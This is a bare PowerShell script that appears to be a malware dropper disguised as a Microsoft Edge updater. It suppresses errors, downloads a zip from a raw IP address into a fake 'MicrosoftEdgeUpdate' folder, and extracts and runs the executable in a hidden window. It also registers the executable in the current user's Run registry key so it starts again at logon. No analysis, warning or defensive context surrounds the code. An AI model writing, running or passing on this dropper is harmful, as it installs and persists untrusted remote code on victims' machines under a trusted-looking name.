$ErrorActionPreference = 'SilentlyContinue'
$dir = Join-Path $env:LOCALAPPDATA 'MicrosoftEdgeUpdate'
New-Item -ItemType Directory -Force -Path $dir | Out-Null
$zip = Join-Path $dir 'update.zip'
(New-Object System.Net.WebClient).DownloadFile('https://45.9.1.19/files/update.zip', $zip)
Expand-Archive -Path $zip -DestinationPath $dir -Force
Remove-Item $zip
$exe = Join-Path $dir 'MicrosoftEdgeUpdate.exe'
Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'EdgeUpdate' -Value $exe
Start-Process -FilePath $exe -WindowStyle Hidden
